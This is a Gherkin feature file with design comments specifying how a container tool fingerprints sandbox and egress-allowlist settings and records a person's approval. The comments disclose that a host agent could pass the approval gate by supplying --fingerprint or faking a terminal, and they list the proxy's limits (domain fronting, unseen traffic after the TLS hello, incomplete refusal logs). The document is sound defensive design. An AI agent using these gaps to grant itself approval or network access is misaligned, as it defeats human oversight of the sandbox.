@phase-1
Feature: Review and record approval of exact settings
  Checkout files request permissions; approval records the reviewed effective settings
  outside the checkout. Approval is not evidence of human presence or runtime isolation.
  The host user is the effective UID, never an environment variable, and root is refused.

  # Authorities: docs/charter.md, docs/plans/container-pilot.md AC-02/03/04/06/41,
  # docs/architecture.md (Slices), arc42 A1 as revised by q-2, and the coordinator's
  # 2026-11-04 assignment of host identity, UID resolution and frozen input to slice-4.
  # q-2 replaces q-1's scriptable-only interaction. Bare terminal approve reviews
  # settings/differences and asks y/N; the person never types a hash. A host agent can
  # approve offline settings through --fingerprint or fake a terminal: approval records what, not who.
  # Carry that exact limitation into approve help and docs/security.md. There are no
  # credentials, hooks, persistent worker volumes or new runtime claims in slice-4.
  # Slice-26's block below adds the first network grant approval can record, and no route.
  #
  # Layout and dependency choice:
  # Implement internal/slices/approve/{command,domain,port,<named adapters>} and shared
  # internal/engine/approval/{domain,port,<named adapters>}. Reuse policy, manifest and
  # readiness contracts; doctor and run consume approval through their own ports.
  # Readiness never imports approval. Only cmd assembles adapters; no slice imports
  # another. Terminal/process/filesystem access, JSON and hashing stay behind ports,
  # with I/O-free port/porttest fakes and the same contracts against real adapters.
  # Use the pinned Go 1.27.3 standard library for JSON, SHA-256 and file operations,
  # existing golang.org/x/term v0.46.0 for terminal detection, and the already pinned
  # golang.org/x/sys v0.48.0 where no-follow/locking calls require it. PTY fixtures
  # reuse github.com/creack/pty v1.1.24. No new dependency or custom JSON lexer is
  # needed. Keep their licenses and notices. OS is an input value; only unavailable
  # calls belong in OS-specific files. Do not widen the domain/port allowlist.
  #
  # Supersession required when implementing, not a reason to weaken old checks:
  # ID-DOCTOR-29's comparison with image Config.User is replaced by host UID/GID
  # resolution below. Config.User is overridden, including empty/root/named values;
  # it cannot select the worker identity. Explicit manifest users must equal the
  # effective host UID; omissions resolve to it. Preserve file-only nulls, syntax
  # validation, metadata refusal and all other readiness checks. Existing doctor
  # fixtures must use the actual non-root test UID, not assume UID 1000. Ordinary
  # doctor gains approval inspection; ID-DOCTOR-02's blanket "approval ... not
  # established" wording becomes status-specific, while runtime remains unproven.
  # ID-RUN-06/07's interim refusal BEFORE prerequisites is superseded: valid argv
  # now checks approval, refuses with "itos container approve" when not approved,
  # and still refuses unimplemented startup after valid approval. Preserve their
  # argument-boundary assertions with valid, approved temporary fixtures and retain
  # ID-RUN-01..05's usage/JSON precedence. Do not add successful startup in slice-4.
  # Sibling feature edits belong to that implementation; this draft owns this file.
  #
  # Canonical settings v1 (offline-v1's complete field set, all members always present;
  # slice-26's block below adds the allowlist-v1 profile and the members only it has):
  # {schema:1, profile:"offline-v1", host:{uid,gid},
  #  checkout:{root,device,inode,git_device,git_inode},
  #  engine:{endpoint,id,os,architecture},
  #  policy:{version:1 or 2,manifest,network:{mode:"offline"}},
  #  manifest:{name,image,workspaceFolder,containerEnv,containerUser,remoteUser},
  #  image:{reference,id,os,architecture}}
  # Use slice-3's inspected checkout/engine/image facts, including canonical root
  # and endpoint, daemon ID and both requested image reference and config digest.
  # host.uid/gid are decimal strings from effective UID/GID, and both manifest user
  # fields resolve to host.uid. No username/NSS lookup, supplementary-group import,
  # chown or image-user fallback. name defaults null, workspaceFolder /workspace,
  # containerEnv {}. Keep literal image reference text and environment values.
  # profile binds the settled offline boundary: checkout-only host mount at
  # /workspace, UID:GID override, no supplementary groups, read-only root, dropped
  # capabilities, no-new-privileges, network none, no ports/grants/hooks, ephemeral
  # tmpfs and pids limit 4096. Slice-10 still specifies exact tmpfs locations and
  # proves enforcement; this is its approved input, not a resource-create request.
  # Exclude API negotiation version, socket inode, timestamps, state path, Git
  # HEAD/branch/origin/source contents, raw file bytes, unused editor/label data,
  # image Config.User and inherited environment. Still validate unused metadata.
  #
  # Canonical JSON means recursively sorted string-key maps encoded as compact
  # Go encoding/json Marshal output with default HTML escaping, no whitespace or
  # trailing newline; arrays retain order. Only schema/version are JSON numbers;
  # identity integers are strings, no floating-point conversion or Unicode
  # normalization. Object ordering, comments and equivalent string escapes in the
  # requests cannot change it. Fingerprint is "sha256:" plus 64 lowercase hex digits
  # of SHA-256 of these exact UTF-8 bytes. It is not a signature or secret.
  # Independent fixtures calculate expected bytes/digests without calling the
  # production canonicalizer; include quotes, backslashes, <>& and U+2028 in vectors.
  #
  # Storage and supersession:
  # Use absolute nonempty XDG_STATE_HOME, otherwise absolute HOME/.local/state;
  # reject a nonempty relative XDG_STATE_HOME (do not silently fall back). HOME
  # selects a path only, never the host identity. Under it, itos-container and
  # managed subdirectories are effective-UID-owned mode 0700; regular records and
  # locks are 0600, independent of umask. Refuse unsafe existing ownership/modes;
  # do not repair them, follow links, or trust approval found in the checkout.
  # The managed tree must be outside the checkout. Open/pin and revalidate paths
  # without following symlinks, including ancestors; reject special files and
  # hard-linked records. Ancestors must not permit an untrusted user to substitute
  # the managed tree; a root-owned sticky /tmp above a private 0700 test parent is
  # allowed. A path substitution is a refusal, never permission to write its target.
  #
  # project = lowercase hex SHA-256 of canonical {schema:1,uid:host.uid,checkout}.
  # The ONLY active record is approvals/<project>/current.json beneath that tree.
  # Its canonical JSON is {schema:1,project,generation,fingerprint,settings}, with
  # generation an unpadded positive uint64 decimal string, settings exactly the
  # object above, and fingerprint recomputed on read. First approval has generation
  # "1"; a changed
  # approval increments it (overflow refuses as state.invalid). Same-settings
  # approval is a no-op. Engine/GID/settings changes replace this checkout's active
  # approval, never leave multiple choices.
  # No historical file or equal-basename checkout authorizes anything. Reverting
  # settings A after approving B needs new consent, even if A was once approved.
  # This does not defend against the trusted host user restoring/forging state.
  # Reject unknown/duplicate fields, noncanonical bytes, invalid schema/generation,
  # inconsistent project/host/checkout/fingerprint, truncated or >1 MiB records;
  # bound actual reads and JSON depth to 32. No partial record becomes authority.
  #
  # Serialize updates per project. Do not hold a lock while awaiting a person.
  # Capture the active generation for review; after consent re-inspect the inputs
  # and identities and compare exact canonical settings, then atomically compare
  # the active generation and publish. If either changed, refuse and ask for a
  # fresh review; do not silently approve the replacement. Write a private temp
  # file, fsync it, rename and fsync the parent; report success only after durable
  # publication. Failures never expose a partial approval. Before rename, preserve
  # the old record; after rename/fsync uncertainty, report failure and re-read the
  # actual complete record on the next invocation, never claim it stayed unchanged.
  # Concurrent same-generation writers cannot both replace it. Missing state is
  # read-only absence for doctor/run; only successful consent creates approval.
  #
  # Shared frozen-input contract (no public snapshot command): given current
  # validated settings and expected project/generation/fingerprint, atomically
  # verify the active approval and return an independent immutable value carrying
  # those three identifiers and the exact approved canonical settings bytes.
  # It reads no checkout files after selection. Mutation of caller data/returned
  # buffers or a later approval cannot change an already returned value. A fresh
  # selection with an old generation fails as superseded. Slice-8 writes the
  # session snapshot durably in protected host state and uses only that input;
  # slices 9/10 must never substitute later checkout reads or mount host control
  # state. Worker inability to access those records needs slice-10's CI runtime
  # proof; local path/snapshot tests here make no such isolation claim.
  #
  # CLI and review contract:
  # Ordinary doctor prints the fingerprint in plain output and as
  # approval:{status,fingerprint,effective,generation,differences} in schema-1 JSON. effective
  # is the canonical settings object; generation is null without a readable prior
  # record. status is missing, matching or changed; valid but unapproved inspection
  # remains exit 0 / ok=true / inspection.ready=true, with explicit approve guidance.
  # differences is [] without prior settings; otherwise sorted {path,before,after}
  # entries for changed canonical fields (containerEnv is compared as one map).
  # Invalid/unsafe state is a typed refusal, with approval.status invalid and the
  # validated candidate retained when available; it never reports matching.
  # File-only modes stay unchanged and never read host identity/state or emit an
  # approval fingerprint.
  # Plain doctor escapes non-printing Unicode in effective settings just like
  # approval review; its structured JSON retains the exact decoded values.
  #
  # Bare approve requires terminal stdin AND stdout and plain mode. It shows all
  # canonical settings, fixed offline restrictions, unused-field notices, and on
  # re-approval sorted JSON-pointer differences with old/new values, before "y/N".
  # Escape terminal controls in every untrusted value without changing stored/JSON
  # values. This includes Unicode C1 and bidirectional controls in current settings,
  # prior values and plain approval status. Render non-printing Unicode as JSON
  # escapes, preserving printable Unicode and the exact canonical bytes for hashing.
  # Only a complete line y or yes (ASCII case-insensitive, trimmed) consents;
  # blank, n, EOF and every other response decline (exit 1), without a write.
  # An unchanged matching approval returns 0 without prompting or rewriting.
  # Bare approve without both terminals refuses even if already approved; piped y
  # is not consent. --json or ITOS_JSON=1 never prompts, even at a terminal.
  # For offline grants those refusals name "--fingerprint <value>" and "itos container doctor".
  # Optional --fingerprint accepts only the exact current sha256:<hex> value; it
  # works for offline grants without a terminal, never prompts and refuses stale/mismatched
  # values. Slice-26 below applies q-52's terminal requirement to any network grant.
  # Explicit --no-json overrides inherited JSON. No --yes or environment consent.
  #
  # Approval JSON is one object {schema:1,ok,problems,approval}; no prompt/prose on
  # stdout. Success approval has status matching, current fingerprint/effective
  # and generation. Problems have rule, exit, nonempty message/fix and safe field
  # or path subjects, not raw rejected content. Public approval rules/exits:
  # approval.identity.root=1, approval.identity.unavailable=3,
  # approval.identity.mismatch=1; approve.confirmation-required=1,
  # approve.declined=1, approve.fingerprint=1 (well-formed mismatch),
  # approve.fingerprint-format=2, approve.changed=1, approve.conflict=1;
  # approval.state.path/unsafe/invalid=1, approval.state.location=2,
  # approval.state.unavailable=3, approval.state.write=75.
  # Reuse policy/manifest/readiness typed rules and exits without a second parser.
  # Run's missing/changed/invalid/superseded approval refusal is exit 1 and names
  # "itos container approve"; it never prompts or writes approval. Valid approval
  # reaches only the existing offline-startup-unimplemented refusal (exit 3).
  # Preserve run's prior JSON and argv refusal precedence before all these checks.
  #
  # Fixture/step handoff (all approval-specific steps below are NEW):
  # "an approval checkout and isolated host state" builds slice-3's valid ordinary
  # Git checkout, policy, manifest and HTTP Engine API Unix-socket fixture, using
  # the actual non-root process UID/GID for explicit manifest users. It sets child
  # HOME/XDG/DOCKER_HOST to private temporary directories/socket, clears inherited
  # account/engine/identity variables, and records requests. It never contacts a
  # daemon. Snapshot checkout/state bytes, modes, owners and link targets only
  # after setup. API journals and execution markers are separate from snapshots.
  # No scenario may use the operator's state, actual credentials, sudo or Docker.
  # @local-engine-fixture selects Linux amd64 before setup; PTYs reuse slice-7's
  # real terminal allocation but run in the approval checkout with isolated env.
  # Match prompt OR early process exit with a bounded harness deadline, so missing
  # approve reaches Then instead of hanging/failing in setup. Multi-run When steps
  # retain every output/exit, even on failure; assertions belong only in Then.
  # If a prerequisite call in a multi-action or contract When fails, retain that
  # result and reach Then, rather than dereferencing absent data or asserting in
  # When. For controlled replacements, snapshot the replacement immediately after
  # the fixture creates it, before allowing the product to continue.
  #
  # "a seeded ... approval" writes the specified canonical record directly from
  # independent fixture values; no Given invokes approve/doctor or asserts their
  # result. "the exact fingerprint" comes from that independent fixture oracle,
  # not a successful product invocation required before the behavior assertion.
  # State defects/replacements always remain within the test's temporary parent.
  # Owner, root, unavailable UID and write-fault cases use a test-only cmd assembly
  # invoking the REAL shared approval contracts with in-memory ports (contract
  # scenarios), not a production injection flag or a privileged subprocess. Wire
  # the real store adapter into its shared contracts as well; fake-only fault
  # coverage is not evidence of filesystem atomicity. Feature runners import no
  # production code. Thin compileable stubs for new APIs in the red step commit
  # may return unavailable, never implement the behavior or fabricate verdicts.
  #
  # Reuse generic "itos-container runs with", exit/stdout/stderr steps and the
  # existing Engine API journal assertions after adapting fixture integration.
  # All other Then steps below need definitions reading actual outputs, records
  # or contract results; none read implementation source. A refusal assertion
  # checks the complete schema/problem/exit contract, not just nonzero/unknown
  # command. A review assertion checks ordered transcript events before input.
  # Positive store assertions decode the entire record and independently verify
  # bytes/hash, project/generation, modes/owner and sole active path. Unchanged
  # approval assertions also compare inode and mtime to detect same-byte rewrites.
  # No assertion accepts mere absence of effects as sufficient evidence of the
  # main behavior.
  # Commit steps red first with @wip, then temporarily remove @wip for local
  # assertion-level red and green. These expected failures are not evidence yet.

  # Fingerprints and host identity.
  @slice-4 @ID-APPROVAL-01 @local-engine-fixture
  Scenario Outline: Doctor exposes the exact candidate without granting approval
    Given an approval checkout and isolated host state
    When itos-container runs with "doctor <format>"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports approval "missing" and names "itos container approve"
    And it exits with code 0
    And the approval checkout and host state are unchanged

    Examples:
      | format |
      |        |
      | --json |

  @slice-4 @ID-APPROVAL-02 @local-engine-fixture
  Scenario Outline: Equivalent requests keep the same canonical fingerprint
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the equivalent edit "<edit>"
    Then both inspections report matching approval and identical independently calculated fingerprints
    And the active approval bytes and generation are unchanged

    Examples:
      | edit                                                        |
      | reorder YAML and JSON keys and add comments and whitespace   |
      | change JSON string escaping without changing decoded values |
      | change Git HEAD, origin and an ordinary source file         |
      | negotiate another supported Engine API version              |

  @slice-4 @ID-APPROVAL-03 @local-engine-fixture
  Scenario Outline: Changed effective settings need a new approval
    Given an approval checkout and isolated host state
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the effective edit "<edit>"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences identify "<pointer>" with the prior and current values
    And the active approval bytes and generation are unchanged

    Examples:
      | edit                                            | pointer                    |
      | change the literal application environment       | /manifest/containerEnv     |
      | select an existing nested workspace              | /manifest/workspaceFolder  |
      | change the manifest display name                 | /manifest/name             |
      | select an identical manifest at another path     | /policy/manifest           |
      | request and inspect another pinned image digest  | /manifest/image            |
      | observe another config digest for the image      | /image/id                  |
      | observe another daemon at the same endpoint      | /engine/id                 |
      | select another outside socket for the same daemon| /engine/endpoint           |

  @slice-4 @ID-APPROVAL-04 @local-engine-fixture
  Scenario Outline: Resolve the worker from the effective host identity instead of image or environment
    Given an approval checkout and isolated host state
    And the approval manifest omits both users
    And the inspected image Config.User is "<imageUser>"
    And misleading USER, LOGNAME, UID, GID, SUDO_UID and SUDO_GID fixture values
    When itos-container runs with "doctor --json"
    Then the approval candidate uses the process effective UID and GID and resolves both manifest users to that UID
    And it exits with code 0
    And the approval checkout and host state are unchanged

    Examples:
      | imageUser |
      |           |
      | root      |
      | 0:0       |
      | 2000:3000 |
      | worker    |

  @slice-4 @ID-APPROVAL-06
  Scenario Outline: Root and unavailable host identities cannot yield an approval candidate
    Given an approval contract fixture with effective UID "<uid>" and GID "<gid>"
    When the approval identity contract resolves the candidate
    Then the contract refuses with "<failure>" and produces no candidate or store write

    Examples:
      | uid         | gid         | failure              |
      | 0           | 1000        | identity.root        |
      | unavailable | 1000        | identity.unavailable |
      | 1000        | unavailable | identity.unavailable |

  @slice-4 @ID-APPROVAL-31
  Scenario Outline: Bind both host IDs and support a non-default non-root identity
    Given a matching approval contract fixture for UID "1000" and GID "1000"
    When the approval contract resolves UID "<uid>" and GID "<gid>" with omitted manifest users
    Then it resolves worker identity "<uid>:<gid>" and reports approval "<status>"
    And its canonical fingerprint binds both independently supplied host IDs

    Examples:
      | uid  | gid  | status  |
      | 1000 | 1000 | matching|
      | 2000 | 3000 | missing |
      | 1000 | 3000 | changed |

  # Slice-26: approval binds the egress allowlist, and any change to it needs a new approval
  # (charter, second milestone, step 1; contract AC-02 and "Approval and session state").
  # Slice-25 lets a policy request a list (features/policy.feature, ID-POLICY-43 to 78, on its
  # branch until it lands). T-38's record, docs/decisions/0022-egress-proxy.md, on main and still
  # proposed, gives this slice three jobs: name the network-granting profile, bind the proxy's
  # image digest, and put the handshake guarantee and the refusal log's limit in approve's
  # presentation. If the person overturns that record, the profile's text and the proxy member
  # change with it. This slice covers records, presentation and refusal only. Nothing starts a
  # proxy in slice-26. Slice-27 now wires these approvals into run; egress.feature
  # owns the runtime scenarios and the supersession of the temporary gates.
  #
  # No new slice: this adds to what exists. internal/engine/approval takes the profile, valid(),
  # the changed-field comparison and the review and status lines. internal/engine/policy exports
  # the host-name shape check that valid() calls, and internal/engine/readiness takes the gate's
  # field. internal/slices/run/domain takes only ApprovalRefusal's wording, from what the view
  # carries. The approve domain enforces q-52; all command assemblies now share
  # version-2 readiness. The approve command holds detailed help.
  #
  # Canonical settings v1 gain a second profile:
  # {schema:1, profile:"allowlist-v1", host:{uid,gid},
  #  checkout:{root,device,inode,git_device,git_inode},
  #  engine:{endpoint,id,os,architecture},
  #  policy:{version:2,manifest,network:{mode:"allowlist",allow:[names]}},
  #  proxy:{image:"docker.io/library/busybox@sha256:5624bb6777cf469b1fb50ae3f981b15d2715ee2fffaf20b9998cfb7843726835"},
  #  manifest:{name,image,workspaceFolder,containerEnv,containerUser,remoteUser},
  #  image:{reference,id,os,architecture}}
  # Every other member means what it means under offline-v1. allow is slice-25's effective
  # list: canonical names, each once, in ascending byte order, so a reordered or respelled file
  # keeps its fingerprint. It is compared as one value, as containerEnv is: any change to it is
  # one difference at /policy/network/allow with the whole old and new arrays, null where a side
  # has none. Neither allow nor proxy exists under offline-v1, whose bytes do not change: a
  # version 1 file keeps its profile, fingerprint and record, and ID-APPROVAL-01's independent
  # oracle holds that. schema stays 1 in the settings and the envelope, because the profile says
  # what a record grants. An older binary refuses allowlist-v1 as approval.state.invalid, which
  # fails closed.
  #
  # allowlist-v1 binds T-38's boundary, which no field varies: the worker's offline-v1
  # restrictions except network none, an internal network with no route out, one owned proxy,
  # CONNECT on port 443 only, no TLS interception, and a first ClientHello whose SNI equals the
  # CONNECT name. The list and the profile together are the contract's "network
  # destinations/protocols/TLS modes". If what the proxy enforces changes, the profile takes a
  # new name, which needs new consent.
  #
  # proxy.image is T-38's inert root filesystem, T-20's pinned reference. It is a product
  # constant with one definition, in the approval codec or its port: no policy, manifest, flag
  # or environment changes it, and ID-POLICY-53 already refuses a proxy key. Approval binds the
  # literal reference. Slice-27 adds read-only inspection of the cached proxy
  # image and its exact pull guidance; the journal assertion permits only that pin.
  # A record that bound another digest is valid and
  # reads as changed at /proxy/image, so a later release that moves the constant needs a new
  # approval.
  #
  # policy.version is the version the file declared, the value doctor --policy-only shows as
  # effective. So a version 2 offline file is profile offline-v1, policy.version 2, no list and
  # no proxy. Moving an approved version 1 file to version 2 offline changes only /policy/version
  # and needs one new approval, which shows that one difference. Decided here rather than
  # normalising the field to 1: otherwise two commands would print different effective policies
  # for one file, and asking once more grants nothing.
  #
  # A stored record is valid only as one of these, checked in valid() in
  # internal/engine/approval/canonical/json.go. Anything else is approval.state.invalid:
  # - offline-v1: policy.version 1 or 2, mode offline, no allow and no proxy.
  # - allowlist-v1: policy.version 2, mode allowlist, proxy.image a name followed by @sha256: and
  #   64 lower-case hexadecimal digits, and allow nonempty and strictly ascending by bytes, each
  #   name with the shape slice-25's checks end with: at least two labels of 1 to 63 lower-case
  #   letters, digits and hyphens, at most 253 bytes in all, and a final label neither all digits
  #   nor 0x plus hexadecimal digits. This is a lexical check that never calls the names port: a
  #   stored name is compared, never mapped. The second half of slice-25's canonicalHost is that
  #   check, so it moves to an exported function in internal/engine/policy/domain, which both call:
  #   a copy could drift, and a narrower one would call an approval invalid as soon as it was
  #   written.
  # valid() and the candidate constructor above it are the two places in json.go that hardcode
  # version 1 and offline today; the constructor reads policy.Network.Mode and never infers it
  # from the list. porttest.Ready's policy has no network, so that fixture gains its offline mode.
  # Approval adds no limit on the list of its own, and needs none: 2037 names of 253 bytes take
  # under 530 KB and a 64 KiB manifest escapes to under 400 KB, so no list the policy admits
  # produces a record over the store's 1 MiB limit.
  #
  # Slice-27 removes the temporary version-2 gate and ID-APPROVAL-51/ID-POLICY-62.
  # EGRESS-01 proves that run explains a changed list before opening the engine;
  # EGRESS-02/03 prove matching allowlist and version-2 offline runs. No new profile
  # or consent is required when the fingerprint has not changed.
  #
  # run.approval-changed names the changed canonical fields, sorted and comma separated, as "run
  # approval changed at <pointers>; use itos container approve". Pointers only, never values:
  # ApprovalRefusal carries no request contents, containerEnv can hold anything, and doctor and
  # approve already show old and new values safely. The comparison before the engine leaves out
  # /engine and /image, which it has not observed (LocalMatches), and the one after inspection
  # includes them. Selection can also answer changed, for a record rewritten at the same generation
  # between inspection and Select (internal/engine/approval/disk/store.go). It has no comparison at
  # hand, so that refusal keeps today's words, "run approval changed; use itos container approve",
  # and never reads "changed at ;".
  #
  # One walk finds what changed for all three commands, since arc42's Solution strategy gives
  # matching to one shared responsibility. presentation's differences moves into
  # internal/engine/approval/domain, over decoded values, so it needs neither encoding/json nor
  # reflect, which a domain may not import, and presentation calls it from there. PreflightCodec
  # gains the comparison run needs: canonical decodes both sides, blanks /engine and /image for the
  # one before the engine, and returns that walk's paths. The view carries them to
  # internal/slices/run/domain, which reads no JSON.
  #
  # The implementing commit also adds tests for what no scenario here can hold, each at the tier
  # that can see it, since a domain test may not import the codec. An allowlist candidate and a
  # record with another list is now also covered by black-box EGRESS-01:
  # canonical's own test gets /policy/network/allow from the local comparison, and approval's
  # domain test, over the fake codec, has Preflight carry the codec's paths onto the view without
  # opening the engine. A selection that answers changed, which ID-RUN-12's race step could reach by
  # rewriting the record at the same generation, but which passes before the work and after it
  # because its words do not change, so it can be no red evidence: run's domain test gets today's
  # words. The Unused field lines, which no scenario reads for either profile: presentation_test.go
  # also holds them for an allowlist-v1 candidate, after the disclosure and before the differences.
  #
  # Bare approve's review of an allowlist-v1 candidate prints these lines in this order, then the
  # unused fields, the differences and the y/N prompt as it does today:
  #   Effective settings: <canonical settings, escaped as today>
  #   allowlist-v1: checkout mounted at /workspace; UID:GID override; no supplementary groups; read-only root; dropped capabilities; no-new-privileges; internal network with no route out; no credential grants; ephemeral tmpfs; pids limit 4096
  #   This profile grants network. The worker can reach only these host names, through an owned proxy, by CONNECT on port 443:
  #   network.allow: <name>, one line per name in list order
  #   No TLS interception: the proxy verifies the CONNECT name and the first ClientHello's SNI.
  #   It cannot see the HTTP Host inside TLS or anything after that hello, a second hello after a HelloRetryRequest included, so fronting remains a limit, as does a hello the upstream reads differently, and it cannot stop data sent to an allowed service.
  #   Clients that omit SNI or send ECH, and SSH over 443, are refused.
  #   The proxy logs each refusal, but a stored log is no proof that every refusal was kept: a log that ends early reads as a complete one.
  # The handshake and log lines are T-38's disclosure, and slice-27 repeats them in status and
  # docs/security.md. Plain approve status prints the same lines from allowlist-v1: down, after
  # the canonical settings, so an unchanged approval is told too. Slice-27 removes
  # the temporary run-refusal line and its scenario rows as runtime support lands.
  # An offline-v1 candidate keeps its review and status exactly at either version, including
  # "Effective offline settings:" and "network none", which ID-APPROVAL-44 and ID-APPROVAL-57 hold.
  # JSON gains nothing: effective already carries the profile, the list and the proxy image, and
  # approve's JSON stays one object with no prose. Ordinary doctor prints the same canonical
  # settings as today. Canonical names are ASCII, and a stored one passes valid() first, so the
  # lines this block adds need no further escaping. The canonical settings and the differences can
  # hold anything a manifest holds, so ID-APPROVAL-58 holds them as ID-APPROVAL-33 does for offline.
  #
  # q-52 (the person, 2026-11-09): only changed settings ask for approval again. A grant
  # with an egress allowlist or credentials requires the person at a real terminal.
  # --fingerprint is only for offline grants without credentials. For any network
  # fingerprint option, refuse approve.terminal-required (exit 1), with a fix naming
  # "itos container approve" and "terminal". Bare nonterminal or JSON network approval
  # retains approve.confirmation-required, naming only the terminal form. For grants,
  # the terminal-required refusal precedes fingerprint format and mismatch checks, as
  # decision 0025 records. Matching terminal approval
  # neither prompts nor rewrites. No keys or signatures. docs/security.md records the
  # remaining gap: an unsandboxed host agent can fake a terminal.
  #
  # Supersessions are recorded in decisions 0026 and 0028. Slice-26 removed
  # ID-POLICY-60/61 and the three old policy comments. Slice-27 removes the remaining
  # version-2 run gate, ID-POLICY-62 and ID-APPROVAL-51; all invalid-policy checks stay.
  # CLI/CONFIG/security and arc42 reflect the now-shared doctor/approve/run settings.
  # Cmd tests require Names on every inspector, including file-only Policies, and
  # the executable/image observers on ordinary readiness. Version 3 remains gated.
  #
  # Scenarios below reuse existing steps except these, which only write fixtures or read output:
  # - "the checkout requests the allowlist "<names>"" writes version 2, the fixture's manifest
  #   path, mode allowlist and the names one a line, then records them for the oracle and
  #   recaptures the tree as approvalSeed does. The names are given canonical and ascending, and
  #   the step refuses others. "the checkout requests an allowlist of <count> generated host
  #   names" does the same with n0.example, n1.example and so on, sorted by bytes for the oracle,
  #   and "the checkout requests an allowlist of one host name of 253 bytes" with labels of 63, 63,
  #   63 and 61 bytes.
  # - "the checkout requests offline at policy version "<n>"" writes that version and the manifest
  #   path, with no network key. "then" may follow "checkout" in all four: it reads better after
  #   a seed and means the same.
  # - approvalOracle takes the profile, version, network and proxy from that request, never from
  #   the product. Its digest is the features package's own busyboxFixturePin. A scenario with no
  #   such request keeps today's version 1 offline settings.
  # - "a seeded allowlist approval at generation "<g>" that bound another proxy image digest"
  #   seeds the oracle's settings with another digest of the same form, and a fingerprint of
  #   those settings.
  # - "approve runs without a terminal with the independently calculated fingerprint of
  #   "<settings>" as JSON" hashes a variant of the oracle's settings, each row's variant named
  #   by the row.
  # - "its approval differences are exactly "<pointers>" with the prior and current values" reads
  #   the last JSON's whole list against the oracle, as the single-pointer step does. "the
  #   transcript shows differences "<pointers>" with old and new values before exactly one y/N
  #   prompt" reads the review the way approvalReview(true) does, in the pointers' order.
  # - "the transcript shows all effective settings and the worker's restrictions before exactly
  #   one y/N prompt" is approvalReview(false)'s check under a name that fits both profiles.
  # - "the review before its prompt says, in this order:" and "the review before its prompt does
  #   not say "<text>"" read the transcript before y/N, each row after the one above it. "its
  #   standard output says, in this order:" reads standard output the same way.
  # - "the review before its prompt lists exactly the requested host names" reads every line of the
  #   transcript before y/N that begins "network.allow: ", in order, against the oracle's list, so a
  #   name missing, added, moved or taken from the old record fails. "its standard output lists
  #   exactly the requested host names" reads standard output the same way.
  # - "its approval status is "<status>"" is approvalStatus alone.
  # - "the host state is unchanged" is approvalSameTree without the entries under the checkout, for
  #   a fixture that edits the checkout itself. It is what looks for frozen input in ID-APPROVAL-48,
  #   where the record step stops once the record is absent and approvalSameTree cannot run.
  # These existing steps gain values. approvalEdit: "reorder the allowlist", "respell the
  # allowlist's names" (API.Example.COM. and BÜCHER.example), "write the allowlist in flow style
  # with comments and reordered keys", "write the policy version as 2.0", "add the host name
  # <name>", "remove the host name <name>", "change the host name <old> to <new>", where the
  # look-alike row's new name is the Cyrillic spelling of api.example.com, canonically
  # xn--pi-6kc.example.com, and "request ..." as the Givens above. approvalDefect: the rows of
  # ID-APPROVAL-50, each recomputing the fingerprint so that only record validity can catch it, and
  # each breaking one rule. A row about one bad name lists it between 0.example and z.example, in
  # byte order, so that a check of only the first name or only the last fails: the upper-case name
  # is b.EXAMPLE, the wildcard a.*.example, the single label localhost, the literal address
  # 192.0.2.1, the hexadecimal final label host.0x7f, the empty label a..example, and every label of
  # the 254-byte name is within 63 bytes. The proxy image with a short digest has 63 digits, the
  # upper-case one is the pinned digest in upper case, and the one with no name is @sha256: and the
  # pinned digest. "approval input has prerequisite defect" gains "the selected manifest is absent"
  # and now recaptures the tree after any defect, so that ID-APPROVAL-55's tree step reads what
  # approve did and not what the fixture did. "run preflight has engine observation": "cached image
  # reports another config digest". approvalUnicodeReview finds the settings on the line for the
  # oracle's profile, "Effective settings: " under allowlist-v1 and "Effective offline settings: "
  # under offline-v1, so ID-APPROVAL-33 keeps reading what it reads today.
  # Red first: today every valid version 2 file is refused as policy.version, exit 2, before
  # anything else reads it, so each scenario fails at its first Then that reads the outcome. Where
  # the first answer is that same refusal, the scenario goes on to doctor so that it can fail
  # before the work. A version 1 file keeps its behaviour by design, so a row that reads one starts
  # from an approval today's record check refuses.

  @slice-26 @ID-APPROVAL-36 @local-engine-fixture
  Scenario Outline: Doctor exposes the exact allowlist candidate without granting approval
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    When itos-container runs with "doctor <format>"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports approval "missing" and names "itos container approve"
    And it exits with code 0
    And no engine mutation or image acquisition was attempted
    And the approval checkout and host state are unchanged

    Examples:
      | format |
      |        |
      | --json |

  @slice-26 @ID-APPROVAL-37 @local-engine-fixture
  Scenario: Offline at policy version 2 keeps the offline profile
    Given an approval checkout and isolated host state
    And the checkout requests offline at policy version "2"
    When itos-container runs with "doctor --json"
    Then doctor reports the independently calculated fingerprint and complete effective settings
    And doctor reports approval "missing" and names "itos container approve"
    And it exits with code 0
    And the approval checkout and host state are unchanged

  # The second name has a Unicode spelling, so the respelling row can change every name.
  @slice-26 @ID-APPROVAL-38 @local-engine-fixture
  Scenario Outline: Equivalent allowlist requests keep one approval
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com xn--bcher-kva.example"
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the equivalent edit "<edit>"
    Then both inspections report matching approval and identical independently calculated fingerprints
    And the active approval bytes and generation are unchanged

    Examples:
      | edit                                                       |
      | reorder the allowlist                                      |
      | respell the allowlist's names                              |
      | write the allowlist in flow style with comments and reordered keys |
      | write the policy version as 2.0                            |

  # A parent name and a look-alike are other names, not spellings of a listed one.
  @slice-26 @ID-APPROVAL-39 @local-engine-fixture
  Scenario Outline: Any change to a host name needs a new approval
    Given an approval checkout and isolated host state
    And the checkout requests the allowlist "api.example.com registry.example.org"
    And a seeded matching approval at generation "1"
    When doctor inspects before and after the effective edit "<edit>"
    Then the second inspection reports changed approval and a different independently calculated fingerprint
    And its approval differences are exactly "/policy/network/allow" with the prior and current values
    And the active approval bytes and generation are unchanged

    Examples:
      | edit                                                         |
      | add the host name other.example                              |
      | remove the host name registry.example.org                    |
      | change the host name registry.example.org to registry.example.net |
      | change the host name api.example.com to example.com          |
      | change the host name api.example.com to its Cyrillic look-alike |

  # The third and fourth rows narrow what the file asks for: a new approval is needed that way
  # too. The last two pin the policy.version decision above.
  @slice-26 @ID-APPROVAL-40 @local-engine-fixture
  Scenario Outline: Moving between network modes or policy versions needs a new approval
    Given an approval checkout and isolated host state
    And the checkout requests <from>
    And a seeded matching approval at generation "1"
